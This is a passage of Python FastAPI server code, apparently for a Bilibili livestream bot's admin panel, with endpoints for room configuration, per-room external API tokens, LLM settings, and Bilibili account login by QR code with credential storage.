        last_exc = await asyncio.to_thread(_rmtree_with_retry)
        if last_exc is not None:
            logger.warning("room %s rmtree failed: %s", room_id, last_exc)
            return JSONResponse(
                {"error": f"房间已停止，但目录删除失败（文件仍被占用）：{last_exc}"},
                status_code=500)
    logger.info("room deleted: %s (backup=%s)", room_id, backup_path or backup_note or "none")
    result: dict[str, Any] = {"ok": True}
    if backup_path:
        result["backup_path"] = backup_path
        result["message"] = f"房间已删除；数据库备份在 {backup_path}"
    elif backup_note:
        result["message"] = f"房间已删除，但**没有备份**：{backup_note}"
        result["backup_warning"] = backup_note
    return result


def _redact_llm_key(data: Any, request: Request) -> Any:
    """非管理员看到的房间配置里，把 llm.api_key 抹掉。

    房间的 config.yaml 在创建时会把全局 LLM 配置整段抄进来，里面带**明文**
    api_key。主播账号能合法读自己房间的配置，于是能顺带读到管理员的密钥。
    前端本来就支持 `********` 掩码（保存时不会把掩码写回去）。
    """
    try:
        _, role, _ = _user_role(request.cookies.get("session", ""))
        if role == "admin" or not isinstance(data, dict):
            return data
        llm = data.get("llm")
        if isinstance(llm, dict) and llm.get("api_key"):
            llm = dict(llm)
            llm["api_key"] = "********"
            data = dict(data)
            data["llm"] = llm
    except Exception:  # 脱敏失败也不能把请求打挂，但要保守：整体不给
        return {}
    return data


@app.get("/api/rooms/{room_id}/config")
async def api_get_room_config(room_id: str, request: Request):
    """获取房间配置."""
    from app.config import get_room_path
    cfg_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
    if not cfg_path.exists():
        return JSONResponse({"error": "这个房间不存在（可能已被删除）"}, status_code=404)
    from app.config import load_config, config_to_dict
    try:
        cfg = load_config(str(cfg_path))
        return _redact_llm_key(config_to_dict(cfg), request)
    except Exception as exc:
        # 422 而不是 500：这是这个房间的配置文件写坏了（ConfigError 里已经有
        # 文件名 + 行号 + 当前值），不是服务端崩了。前端照常把这句话显示出来。
        return JSONResponse({"error": str(exc), "config_error": True}, status_code=422)


@app.post("/api/rooms/{room_id}/config")
async def api_save_room_config(room_id: str, request: Request):
    """保存房间配置."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    from app.config import get_room_path
    cfg_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
    if not cfg_path.exists():
        return JSONResponse({"error": "这个房间不存在（可能已被删除）"}, status_code=404)
    # 不能 200 + {"ok": false}：前端有多处只判断 `res.ok`
    # （例如「保存 AI 配置时顺带写房间」，以及「新建房间后套用模板」），
    # 那些调用会把失败当成功 —— 用户看到「已保存」，实际磁盘还是旧配置，
    # 下次重启机器人用的仍是旧的关键词/签文/AI 设置。
    #
    # 丢到线程里：`update_config_from_dict` 是「读全文 YAML → merge → dump → 写」，
    # 房间配置带 UID 欢迎模板表时实测在事件循环里停顿 27 ms（exe 模式下所有房间共用
    # 这条循环）。单次不大，但这是最常被点的按钮之一。
    err = await asyncio.to_thread(_save_cfg_or_error, body, str(cfg_path), "配置保存")
    if err is not None:
        logger.warning("房间 %s 配置保存失败", room_id)
        return err
    # 让正在跑的 Bot **立刻**用上新配置。
    # 光靠热重载轮询也行（心跳 15 秒一次），但用户点完「保存」再看到机器人还在发
    # 欢迎，会直接判定「改了没用」。同进程模式能马上重载，所以这里直接叫它。
    # 重载要重读一遍 YAML，同样丢线程。
    hot = await asyncio.to_thread(_apply_config_to_running_bot, room_id)
    return {"ok": True, "hot_applied": hot}


@app.get("/api/rooms/{room_id}/config/export")
async def api_room_config_export(room_id: str, request: Request):
    """导出房间配置为 JSON 下载。"""
    from app.config import get_room_path
    cfg_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
    if not cfg_path.exists():
        return JSONResponse({"error": "这个房间不存在（可能已被删除）"}, status_code=404)
    try:
        from app.config import load_config, config_to_dict
        cfg = load_config(str(cfg_path))
        data = _redact_llm_key(config_to_dict(cfg), request)
        return JSONResponse(data)
    except Exception as exc:
        # 和「读配置/存配置」同口径：这是这个房间的配置文件写坏了，不是服务端崩了
        return JSONResponse({"error": str(exc), "config_error": True}, status_code=422)


@app.post("/api/rooms/{room_id}/config/import")
async def api_room_config_import(room_id: str, request: Request):
    """导入 JSON 配置覆盖房间配置。"""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    from app.config import get_room_path
    cfg_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
    if not cfg_path.exists():
        return JSONResponse({"error": "这个房间不存在（可能已被删除）"}, status_code=404)
    err = await asyncio.to_thread(_save_cfg_or_error, body, str(cfg_path), "配置导入")
    if err is not None:
        return err
    return {"ok": True}


# ══════════════════════════════════════════════════════════════
#  房间级 API 外部接口配置
# ══════════════════════════════════════════════════════════════


def _apply_config_to_running_bot(room_id: str) -> str:
    """让**正在跑**的机器人立刻重读配置。返回给前端的状态串。

    - `"instant"`：同进程模式，已经当场重载了；
    - `"pending"`：子进程模式，它自己的心跳循环最多 15 秒会重载；
    - `"not_running"`：房间没在跑，下次启动自然用新配置。

    为什么要有这个函数：`self.config` 以前是构造时的快照、永不重读，
    用户在界面上关掉欢迎/改关键词/关致谢，保存后机器人**照旧按老配置跑**，
    而界面上写着「已保存」——用户的原话是「更改设置都没用」。
    """
    try:
        from app.process_manager import _inproc_bots  # noqa: PLC0415

        entry = _inproc_bots.get(room_id)
        if entry is not None:
            holder = entry[0] if isinstance(entry, tuple) else {}
            robot = holder.get("robot") if isinstance(holder, dict) else None
            if robot is not None and hasattr(robot, "reload_config"):
                robot.reload_config()
                return "instant"
    except Exception as exc:  # noqa: BLE001
        logger.warning("room %s 配置热应用失败（子进程会在心跳里重载）：%s", room_id, exc)
    try:
        if room_status(room_id) == "running":
            return "pending"
    except Exception:  # noqa: BLE001
        pass
    return "not_running"


def _save_cfg_or_error(body: dict, path: str, what: str) -> JSONResponse | None:
    """保存配置；返回 None 表示成功，否则返回可以直接 return 的响应。

    配置**文件本身**坏了（YAML 语法错、根节点不是键值对）以前只能返回
    「保存失败（详见服务端日志）」—— 用户根本不知道去改哪一行。现在把
    ConfigError 的原文（带文件名 + 行号 + 当前值）作为 422 返回。
    """
    from app.config import ConfigError, update_config_from_dict
    try:
        ok = update_config_from_dict(body, path)
    except ConfigError as exc:
        return JSONResponse({"ok": False, "error": str(exc), "config_error": True},
                            status_code=422)
    if not ok:
        return JSONResponse({"ok": False, "error": f"{what}失败（详见服务端日志）"},
                            status_code=500)
    return None


def _cfg_dict(value: Any) -> dict:
    """把 yaml 解出来的任意形状收成 dict。

    用户手改 config.yaml 很容易写成 `web_ui:`（空值 → None），或者整份粘成一个
    列表/字符串。以前这些形状解出来是什么就用什么，紧接着 `.get()` / `.update()`
    直接抛异常 —— 结果是**一个房间**的配置写坏，`/api/rooms` 整个 500，
    后台连房间列表都打不开，也就没法进去把它改回来。
    """
    return value if isinstance(value, dict) else {}


def _ensure_web_ui(raw: dict) -> dict:
    """取出 raw["web_ui"]；不是 dict 就换成一个空 dict 并写回去。"""
    web_ui = _cfg_dict(raw.get("web_ui"))
    raw["web_ui"] = web_ui
    return web_ui


def _load_room_raw_config_state(room_id: str) -> tuple[Path, dict | None, str]:
    """读取房间 config.yaml，并把「读不出来」和「房间不存在」区分开。

    返回 `(路径, raw, 错误说明)`：

      - 文件不存在        → `(path, None, "")`            → 调用方回 404
      - 文件在但解析失败  → `(path, None, "YAML 错误…")`   → 调用方回 422
      - 解析成功          → `(path, raw, "")`（raw 可能是空 dict）

    为什么不能像以前那样 `except: return {}`：`_save_room_raw_config` 的调用方
    用 `if not raw: 404 room not found` 判断，于是**配置文件写坏**（缩进掉了、
    记事本存成 GBK）的用户点「开启 API」会被告知「房间不存在」——
    他多半会去重建一个房间，而真正要改的是那个文件。
    """
    from app.config import get_room_path
    cfg_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
    if not cfg_path.exists():
        return cfg_path, None, ""
    try:
        raw = _cfg_dict(yaml_load_text(cfg_path.read_text(encoding='utf-8')))
    except Exception as exc:  # noqa: BLE001
        return cfg_path, None, f"{cfg_path} 读取失败：{exc}"
    return cfg_path, raw, ""


def _load_room_raw_config(room_id: str) -> dict:
    """加载房间的原始 config.yaml 内容（形状不合法时给空 dict，绝不返回非 dict）。

    需要区分「文件不存在」和「文件坏了」时用 `_load_room_raw_config_state`。
    """
    _path, raw, _err = _load_room_raw_config_state(room_id)
    return raw or {}


def _save_room_raw_config(room_id: str, raw: dict) -> bool:
    """保存 dict 到房间的 config.yaml（原子写，避免半截文件把房间写坏）。

    **失败必须留下痕迹并让调用方知道**：以前这里是裸的 `except: return False`，
    连一行日志都没有，而唯一两个调用方（API 开关 / 重新生成密钥）都把返回值
    丢了 —— 实测写入失败时接口照样回 `200 {"ok": true}`，用户复制走的新密钥
    从来没落盘，外部查询全部 401；「关闭 API」也照样写着「API 已关闭」，
    而磁盘上仍是 `api_enabled: true`，外部接口继续能被查。
    """
    from app.config import atomic_write_text, get_room_path
    cfg_path = get_room_path(room_id, base_dir=_ROOMS_BASE_DIR) / "config.yaml"
    if not cfg_path.exists():
        logger.warning("房间 %s 的配置文件不存在，无法保存：%s", room_id, cfg_path)
        return False
    try:
        atomic_write_text(
            cfg_path,
            yaml.dump(raw, default_flow_style=False, allow_unicode=True),
            backup=True,
        )
        # config.yaml 变了，_room_db_path 的缓存键依赖它的 mtime/size，不用手动清
        return True
    except Exception as exc:  # noqa: BLE001
        # WARNING 而不是 DEBUG：这条对应的用户可见后果是「密钥/开关没生效」，
        # 而且提示语里写的是「详见服务端日志」—— 日志里必须真的有这一行。
        logger.warning(
            "房间 %s 的配置文件保存失败（%s）：%s: %s",
            room_id, cfg_path, type(exc).__name__, exc,
        )
        return False


def _raw_config_guard(room_id: str) -> tuple[dict, Path, JSONResponse | None]:
    """三个「改 config.yaml」的接口共用：读配置 + 给出合适的错误响应。"""
    cfg_path, raw, err = _load_room_raw_config_state(room_id)
    if raw is None and not err:
        return {}, cfg_path, JSONResponse({"error": "这个房间不存在（可能已被删除）"}, status_code=404)
    if raw is None:
        return {}, cfg_path, JSONResponse(
            {"ok": False, "error": err, "config_error": True}, status_code=422)
    # 空 / 缺必填项：往里写 web_ui 会产出一份启动不起来的配置
    if not raw or "room_display_id" not in raw:
        return raw, cfg_path, JSONResponse(
            {"ok": False, "config_error": True,
             "error": f"{cfg_path} 里没有 room_display_id（文件是空的或只写了一半），"
                      f"先把这个房间的配置修好再改 API 设置"},
            status_code=422)
    return raw, cfg_path, None



@app.get("/api/rooms/{room_id}/api_config")
async def api_room_api_config(room_id: str, request: Request):
    """获取房间的 API 外部接口配置。"""
    raw, _cfg_path, err = _raw_config_guard(room_id)
    if err is not None:
        # 配置文件坏了时以前返回「未开启 / 没有密钥」—— 用户看到的是
        # 「我的 API 设置怎么没了」，而真正的问题是文件本身读不出来。
        return err
    web_ui = _cfg_dict(raw.get("web_ui"))
    api_enabled = bool(web_ui.get("api_enabled", False))
    api_token = str(web_ui.get("api_token", "") or "")

    # 构建 API 地址
    if _API_DOMAIN:
        base = _API_DOMAIN.rstrip("/")
    else:
        host = request.headers.get("host", f"{_HTTP_HOST}:{_HTTP_PORT}")
        scheme = request.headers.get("x-forwarded-proto", "http")
        base = f"{scheme}://{host}"
    api_url = f"{base}/api/external/user_stats?room_id={room_id}"

    return {
        "ok": True,
        "api_enabled": api_enabled,
        "has_key": bool(api_token),
        "full_key": api_token,
        "api_url": api_url,
    }


@app.post("/api/rooms/{room_id}/api_toggle")
async def api_room_api_toggle(room_id: str):
    """切换房间的 API 开关。开启时自动生成密钥（如无已有密钥）。"""
    import secrets as _secrets

    raw, cfg_path, err = _raw_config_guard(room_id)
    if err is not None:
        return err

    web_ui = _ensure_web_ui(raw)
    was_enabled = bool(web_ui.get("api_enabled", False))
    new_enabled = not was_enabled
    web_ui["api_enabled"] = new_enabled

    # 开关与密钥都以**磁盘上实际写进去的内容**为准：以前关闭时 `new_key`
    # 一直是空串，于是响应里 `has_key: false` —— 而 token 其实还留在文件里
    existing_key = str(web_ui.get("api_token", "") or "")
    new_key = ""
    masked = ""
    if new_enabled:
        # 开启时：如果有旧 key 则保留，否则自动生成
        if existing_key:
            new_key = existing_key
        else:
            new_key = _secrets.token_hex(32)
            web_ui["api_token"] = new_key
    has_key = bool(new_key or existing_key)
    if new_key:
        t = new_key
        masked = t[:6] + "*" * (len(t) - 10) + t[-4:] if len(t) > 12 else "****"

    if not _save_room_raw_config(room_id, raw):
        # 绝不能回 ok=True：用户会以为「已关闭」/「新密钥可用」，而磁盘没变。
        # 关闭失败的后果尤其严重 —— 外部接口仍然能被别人查到。
        logger.error("房间 %s API %s 保存失败，磁盘内容未改变",
                     room_id, "启用" if new_enabled else "关闭")
        return JSONResponse(
            {"ok": False, "api_enabled": was_enabled, "has_key": bool(existing_key),
             "error": f"配置保存失败，API 开关没有生效（磁盘上仍是"
                      f"{'开启' if was_enabled else '关闭'}状态）。"
                      f"常见原因：config.yaml 只读 / 被其他程序占用 / 磁盘已满。"
                      f"文件：{cfg_path}"},
            status_code=500)

    logger.info("room %s API %s (token=%s)", room_id,
                "enabled" if new_enabled else "disabled", masked or ("已存在" if has_key else "none"))

    return {
        "ok": True,
        "api_enabled": new_enabled,
        "has_key": has_key,
        "key_masked": masked,
        "message": "API 已开启" if new_enabled else "API 已关闭",
    }


@app.post("/api/rooms/{room_id}/api_regenerate")
async def api_room_api_regenerate(room_id: str):
    """重新生成房间的 API 密钥。"""
    import secrets as _secrets

    raw, cfg_path, err = _raw_config_guard(room_id)
    if err is not None:
        return err

    new_key = _secrets.token_hex(32)
    web_ui = _ensure_web_ui(raw)
    web_ui["api_token"] = new_key
    web_ui["api_enabled"] = True

    if not _save_room_raw_config(room_id, raw):
        # 这条路径上「静默失败」最伤：新密钥只出现在响应里，用户会把它抄进
        # overlay / 插件，而磁盘上还是旧密钥 —— 所有外部查询 401，
        # 且界面上显示的就是那把「看起来对但从来不对」的新密钥。
        logger.error("房间 %s API 密钥重新生成后保存失败，新密钥未落盘", room_id)
        return JSONResponse(
            {"ok": False,
             "error": f"新密钥没能写入 {cfg_path}，已经丢弃（旧密钥仍然有效）。"
                      f"常见原因：config.yaml 只读 / 被其他程序占用 / 磁盘已满。"
                      f"请解决后重试"},
            status_code=500)

    t = new_key
    masked = t[:6] + "*" * (len(t) - 10) + t[-4:] if len(t) > 12 else "****"
    logger.info("room %s API key regenerated", room_id)

    return {
        "ok": True,
        "key_masked": masked,
        "full_key": new_key,
        "message": "新密钥已生成",
    }


@app.get("/api/llm_config/export")
async def api_llm_config_export():
    """导出 LLM 配置为 JSON 下载。"""
    return JSONResponse({
        "enabled": _LLM_CONFIG_DICT.get("enabled", False),
        "provider": _LLM_CONFIG_DICT.get("provider", "openai"),
        "api_key": _LLM_CONFIG_DICT.get("api_key", ""),
        "base_url": _LLM_CONFIG_DICT.get("base_url", ""),
        "model": _LLM_CONFIG_DICT.get("model", ""),
        "wake_word": _LLM_CONFIG_DICT.get("wake_word", "ayabot"),
        "temperature": _LLM_CONFIG_DICT.get("temperature", 0.7),
        "top_p": _LLM_CONFIG_DICT.get("top_p", 0.9),
        "max_tokens": _LLM_CONFIG_DICT.get("max_tokens", 150),
        "system_prompt": _LLM_CONFIG_DICT.get("system_prompt", ""),
        "context": _LLM_CONFIG_DICT.get("context", {}),
    })


@app.post("/api/llm_config/import")
async def api_llm_config_import(request: Request):
    """导入 JSON 覆盖 LLM 配置。"""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    for key in ("enabled", "provider", "api_key", "base_url", "model", "wake_word", "temperature", "top_p", "max_tokens", "system_prompt"):
        if key in body:
            _LLM_CONFIG_DICT[key] = body[key]
    if "context" in body and isinstance(body["context"], dict):
        _LLM_CONFIG_DICT.setdefault("context", {}).update(body["context"])
    # 回写 config.yaml
    try:
        cfg_path = Path(_CONFIG_YAML_PATH)
        raw = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
        raw["llm"] = {k: _LLM_CONFIG_DICT.get(k) for k in ("enabled","provider","api_key","base_url","model","wake_word","temperature","top_p","max_tokens","system_prompt")}
        raw["llm"]["context"] = _LLM_CONFIG_DICT.get("context", {})
        atomic_write_text(cfg_path,
                          yaml.dump(raw, default_flow_style=False, allow_unicode=True),
                          backup=True)
    except Exception as exc:
        return JSONResponse({"error": f"保存失败：{exc}"}, status_code=500)
    return {"ok": True}


# ══════════════════════════════════════════════════════════════
#  B站账号管理 API
# ══════════════════════════════════════════════════════════════

_ACCOUNTS_DIR: str = "accounts"


def _get_account_dir(uid: str) -> Path:
    base = _base() / _ACCOUNTS_DIR
    safe = _safe_subdir(base, str(uid))
    if safe is None:
        # 调用方要么已经过中间件校验，要么是内部常量；
        # 走到这里说明有人传了畸形 uid，直接抛，别拼出一个目录外面的路径。
        raise ValueError(f"非法账号 uid: {uid!r}")
    return safe


def _list_accounts() -> list[dict[str, Any]]:
    """扫描 accounts/ 目录列出所有已登录 B站 账号."""
    base = _base() / _ACCOUNTS_DIR
    if not base.exists():
        return []
    accounts: list[dict[str, Any]] = []
    for d in sorted(base.iterdir()):
        if not d.is_dir():
            continue
        uid = d.name
        cred_path = d / "credential.json"
        meta_path = d / "meta.yaml"
        meta = {}
        if meta_path.exists():
            try:
                meta = yaml_load_text(meta_path.read_text(encoding='utf-8')) or {}
            except Exception:
                meta = {}
        has_cred = cred_path.exists()
        nick = meta.get("nickname", "") or meta.get("uname", "") or f"UID:{uid}"
        accounts.append({
            "uid": uid,
            "nickname": nick,
            "has_credential": has_cred,
            "linked_rooms": _get_account_rooms(uid),
        })
    return accounts


def _get_account_rooms(uid: str) -> list[dict[str, Any]]:
    """返回指定 B站 账号关联了哪些房间."""
    linked: list[dict[str, Any]] = []
    rooms_dir = _base() / DEFAULT_ROOMS_DIR
    if not rooms_dir.exists():
        return linked
    for d in sorted(rooms_dir.iterdir()):
        if not d.is_dir():
            continue
        cfg_path = d / "config.yaml"
        if not cfg_path.exists():
            continue
        try:
            cfg = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
        except Exception:
            continue
        account_uid = cfg.get("account_uid", "")
        if str(account_uid) == str(uid):
            linked.append({
                "room_id": d.name,
                "bot_name": _cfg_dict(cfg.get("web_ui")).get("bot_name", ""),
            })
    return linked


@app.post("/api/bili_accounts")
async def api_bili_login_account(request: Request):
    """生成 B站 二维码用于登录账号（保存到 accounts/<uid>/credential.json）."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    account_uid = body.get("uid", "")
    # 不强制 UID — 如果没传，登录后自动从 credential 提取

    # 生成二维码
    try:
        from bilibili_api import login_v2  # noqa: PLC0415
    except Exception:
        return JSONResponse({"error": "B站 接口库没装好，无法查询（请重装或联系作者）"}, status_code=500)

    qr = login_v2.QrCodeLogin(platform=login_v2.QrCodeLoginChannel.WEB)
    await qr.generate_qrcode()
    qr_pic = qr.get_qrcode_picture()
    session_id = str(uuid.uuid4())

    # 直接使用 bilibili_api 生成的二维码图片
    import base64  # noqa: PLC0415

    img_b64 = base64.b64encode(qr_pic.content).decode("ascii")

    _BILI_LOGIN_SESSIONS[session_id] = {
        "qr": qr,
        "qrcode_key": qr._QrCodeLogin__qr_key,  # noqa: SLF001
        "created_at": time.time(),
        "state": "waiting",
        "target_uid": account_uid or "",
    }

    return {
        "ok": True,
        "session_id": session_id,
        "qr_image": f"data:image/png;base64,{img_b64}",
    }


@app.get("/api/bili_accounts")
async def api_list_accounts():
    """列出所有已登录的 B站 账号."""
    return {"accounts": _list_accounts()}


@app.post("/api/bili_accounts/save")
async def api_save_account_credential(request: Request):
    """保存扫码登录后的凭据到 accounts/<uid>/credential.json."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    session_id = body.get("session_id", "")
    sess = _BILI_LOGIN_SESSIONS.get(session_id)
    if not sess:
        logger.warning("bili save: session not found: %s", session_id)
        return {"ok": False, "error": "扫码会话已过期，请重新点「扫码登录」"}

    qr = sess["qr"]
    if not qr.has_done() and not sess.get("cred_cookies"):
        logger.warning("bili save: login not completed for session %s", session_id)
        return {"ok": False, "error": "还没扫码确认，请用 B站 App 扫码并在手机上点确认"}

    target_uid = sess.get("target_uid", "")
    if not target_uid:
        # 如果没传 UID，登录后从 credential 获取
        target_uid = ""

    # 优先使用 status 轮询时当场解析好的完整凭据（B站 编码 URL 兼容）
    if sess.get("cred_cookies"):
        cookies = dict(sess["cred_cookies"])
    else:
        # 兜底：直接取库解析结果（旧版明文 URL 场景）
        try:
            credential = qr.get_credential()
        except Exception as exc:
            logger.warning("bili save: get credential failed: %s", exc)
            return {"ok": False, "error": f"读取登录凭证失败：{exc}"}
        cookies = credential.get_cookies()

    # 统一重建 credential（供 nav 兜底等后续使用）
    from bilibili_api import Credential as _Cred  # noqa: PLC0415

    credential = _Cred(
        sessdata=cookies.get("SESSDATA", ""),
        bili_jct=cookies.get("bili_jct", ""),
        buvid3=cookies.get("buvid3", "") or None,
        dedeuserid=cookies.get("DedeUserID", "") or None,
        ac_time_value=cookies.get("ac_time_value", ""),
    )

    dedeuserid = cookies.get("DedeUserID", "")

    # 如果没传 UID，使用登录后的 DedeUserID
    if not target_uid and dedeuserid:
        target_uid = dedeuserid

    # 兜底：B站 新接口格式变化导致 check_state() 解析不到 DedeUserID 时，
    # 用 SESSDATA 调 nav 接口恢复用户 UID（data.mid）
    if not target_uid and cookies.get("SESSDATA"):
        try:
            from bilibili_api.utils.network import API as _BILI_API, Api as _BILI_Api  # noqa: PLC0415
            nav = await _BILI_Api(**_BILI_API["info"]["valid"], credential=credential).result
            mid = str(nav.get("mid", "") or "")
            if mid and mid != "0":
                target_uid = mid
                logger.warning("bili save: recovered uid from nav: %s", mid[:6])
            else:
                logger.warning("bili save: nav returned no mid (isLogin=%s)", nav.get("isLogin"))
        except Exception as exc:
            logger.warning("bili save: nav fallback failed: %s", exc)

    if not target_uid:
        logger.warning("bili save: no target uid after fallback")
        return {"ok": False, "error": "no target uid (未能从登录结果获取 DedeUserID)"}

    # 保存到 accounts/<uid>/
    acc_dir = _get_account_dir(target_uid)
    acc_dir.mkdir(parents=True, exist_ok=True)

    cred_data = {
        "SESSDATA": cookies.get("SESSDATA", ""),
        "bili_jct": cookies.get("bili_jct", ""),
        "buvid3": cookies.get("buvid3", ""),
        "DedeUserID": dedeuserid,
        "ac_time_value": cookies.get("ac_time_value", ""),
    }
    cred_json = json.dumps(cred_data, ensure_ascii=False, indent=2)
    # 原子写：半截 JSON 会让这个账号永远登录不上，且报错看起来像「凭证失效」
    atomic_write_text(acc_dir / "credential.json", cred_json)
    logger.info("credential saved for account %s", target_uid)

    # 查询用户昵称
    nickname = ""
    try:
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Referer": "https://www.bilibili.com/",
        }
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10), headers=headers) as sess_aio:
            async with sess_aio.get(
                f"https://api.bilibili.com/x/web-interface/card?mid={dedeuserid}"
            ) as resp:
                info = await resp.json()
                if info.get("code") == 0:
                    nickname = info.get("data", {}).get("card", {}).get("name", "")
    except Exception:
        pass

    # 始终写入 meta.yaml（即使昵称获取失败也用 UID 兜底）
    atomic_write_text(acc_dir / "meta.yaml",
                      yaml.dump({"nickname": nickname or f"UID:{dedeuserid}",
                                 "uname": nickname or ""}, allow_unicode=True))

    _BILI_LOGIN_SESSIONS.pop(session_id, None)
    logger.info("bili account saved: uid=%s nickname=%s", dedeuserid, nickname)

    return {
        "ok": True,
        "uid": dedeuserid,
        "nickname": nickname,
    }


@app.get("/api/bili_accounts/status")
async def api_account_login_status(session_id: str):
    """查询账号二维码登录状态."""
    sess = _BILI_LOGIN_SESSIONS.get(session_id)
    if not sess:
        return {"state": "expired"}

    qr = sess["qr"]

    # 二维码硬超时：B站二维码有效期通常 180 秒，60 秒后已经不可靠
    import time as _time2
    elapsed = _time2.time() - sess.get("created_at", 0)
    QR_MAX_AGE = 60  # 60 秒后强制过期

    if elapsed >= QR_MAX_AGE:
        # 不删除 session，给前端留足够时间看到 "timeout"
        return {"state": "timeout"}

    try:
        # 如果此前已解析出完整凭据，直接返回 done
        if sess.get("cred_cookies"):
            return {"state": "done"}

        # 直接用 qrcode_key 轮询 B站 poll 接口（bilibili_api 的 Api 自带 buvid 指纹，
        # 避开 412 风控）。B站 新接口扫码成功后 url 只含 ticket、不再直接携带
        # SESSDATA 等，bilibili_api 17.4.x 的 check_state() 无法适配，
        # 这里自行轮询并在 code=0 时访问 crossDomain URL 收集登录 Cookie。
        from bilibili_api import login_v2 as _lv2  # noqa: PLC0415
        from bilibili_api.utils.network import Api as _BILI_Api  # noqa: PLC0415
        from bilibili_api import Credential as _Cred  # noqa: PLC0415

        _ev = (
            await _BILI_Api(credential=_Cred(), **_lv2.API["qrcode"]["web"]["get_events"])
            .update_params(**{"qrcode_key": sess["qrcode_key"]})
            .result
        )
        _code = _ev.get("code")
        if _code == 86101:  # 未扫码
            return {"state": "waiting"}
        if _code == 86090:  # 已扫码待确认
            return {"state": "scanned"}
        if _code == 86038:  # 过期
            return {"state": "timeout"}
        if _code == 0:  # 登录成功
            _raw_url = _ev.get("url", "")
            _cookies = {
                "SESSDATA": "", "bili_jct": "", "buvid3": "",
                "DedeUserID": "", "ac_time_value": _ev.get("refresh_token", ""),
            }
            # B站 新流程：登录成功后 url 只含 ticket（不再直接带 SESSDATA 等），
            # 需访问该 crossDomain URL，B站 通过 Set-Cookie 下发登录 Cookie。
            if _raw_url:
                try:
                    _headers = {
                        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                        "Referer": "https://www.bilibili.com/",
                    }
                    async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=15), headers=_headers) as _s:
                        async with _s.get(_raw_url) as _r:
                            await _r.read()  # 确保响应被消费，Set-Cookie 写入 cookie jar
                            for _ck in _s.cookie_jar:
                                if _ck.key in _cookies:
                                    _cookies[_ck.key] = _ck.value
                    logger.warning(
                        "bili status: crossDomain visited -> has_sess=%s has_jct=%s dede=%r",
                        bool(_cookies.get("SESSDATA")),
                        bool(_cookies.get("bili_jct")),
                        (_cookies.get("DedeUserID") or "")[:6],
                    )
                except Exception as exc:
                    logger.warning("bili status: crossDomain visit failed: %s", exc)
            sess["cred_cookies"] = _cookies
            logger.warning(
                "bili status: parsed ok has_sess=%s has_jct=%s dede=%r",
                bool(_cookies.get("SESSDATA")),
                bool(_cookies.get("bili_jct")),
                (_cookies.get("DedeUserID") or "")[:6],
            )
            return {"state": "done"}
        return {"state": "waiting"}
    except Exception as exc:
        logger.warning("account login status error: %s", exc)
        return {"state": "error", "message": str(exc)}


@app.delete("/api/bili_accounts/{uid}")
async def api_delete_account(uid: str):
    """删除 B站 账号（解除所有房间的关联）."""
    import shutil  # noqa: PLC0415

    # 先解除所有房间的关联
    rooms_dir = _base() / DEFAULT_ROOMS_DIR
    if rooms_dir.exists():
        for d in rooms_dir.iterdir():
            if not d.is_dir():
                continue
            cfg_path = d / "config.yaml"
            if not cfg_path.exists():
                continue
            try:
                cfg = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}
            except Exception:
                continue
            if str(cfg.get("account_uid", "")) == str(uid):
                cfg.pop("account_uid", None)
                atomic_write_text(
                    d / "config.yaml",
                    yaml.dump(cfg, default_flow_style=False, allow_unicode=True),
                    backup=True,
                )
                logger.info("removed account %s from room %s", uid, d.name)

    # 删除账号目录
    acc_dir = _get_account_dir(uid)
    if acc_dir.exists():
        shutil.rmtree(str(acc_dir))

    logger.info("bili account deleted: %s", uid)
    return {"ok": True}


@app.post("/api/bili_accounts/{uid}/nickname")
async def api_update_account_nickname(uid: str, request: Request):
    """修改 B站 账号的显示名称."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    nickname = _sfield(body, "nickname").strip()
    if not nickname:
        return JSONResponse({"error": "请填写昵称"}, status_code=400)
    meta_path = _get_account_dir(uid) / "meta.yaml"
    try:
        meta = yaml_load_text(meta_path.read_text(encoding='utf-8')) if meta_path.exists() else {}
    except Exception:
        meta = {}
    meta["nickname"] = nickname
    atomic_write_text(meta_path, yaml.dump(meta, allow_unicode=True))
    return {"ok": True, "nickname": nickname}


@app.post("/api/bili_accounts/{uid}/verify")
async def api_verify_account_credential(uid: str):
    """验证 B站 凭证是否仍然有效."""
    cred_path = _get_account_dir(uid) / "credential.json"
    if not cred_path.exists():
        return {"valid": False, "error": "这个账号还没有登录凭证，请先扫码登录"}
    try:
        cred_data = json.loads(cred_path.read_text(encoding="utf-8"))
    except Exception:
        return {"valid": False, "error": "账号凭证文件损坏了，请重新扫码登录"}
    try:
        from bilibili_api import Credential  # noqa: PLC0415
        credential = Credential(
            sessdata=cred_data.get("SESSDATA", ""),
            bili_jct=cred_data.get("bili_jct", ""),
            buvid3=cred_data.get("buvid3", ""),
            dedeuserid=cred_data.get("DedeUserID", ""),
            ac_time_value=cred_data.get("ac_time_value", ""),
        )
        ok = await credential.check_valid()
        return {"valid": bool(ok)}
    except Exception as exc:
        # **不能报 valid: false**：问不到（网络/DNS/B站 接口抽风）不等于失效。
        # 以前这里一律 valid=false，界面就把所有账号标成「凭证失效」，
        # 用户白白重扫一遍二维码 —— 而 cookie 根本没坏。
        return {"valid": None, "unknown": True,
                "error": f"无法连接 B站 校验接口：{exc}"}


# ══════════════════════════════════════════════════════════════
#  Per-Room 数据 API
# ══════════════════════════════════════════════════════════════

#: 「精美导出」一次最多渲染多少条明细。
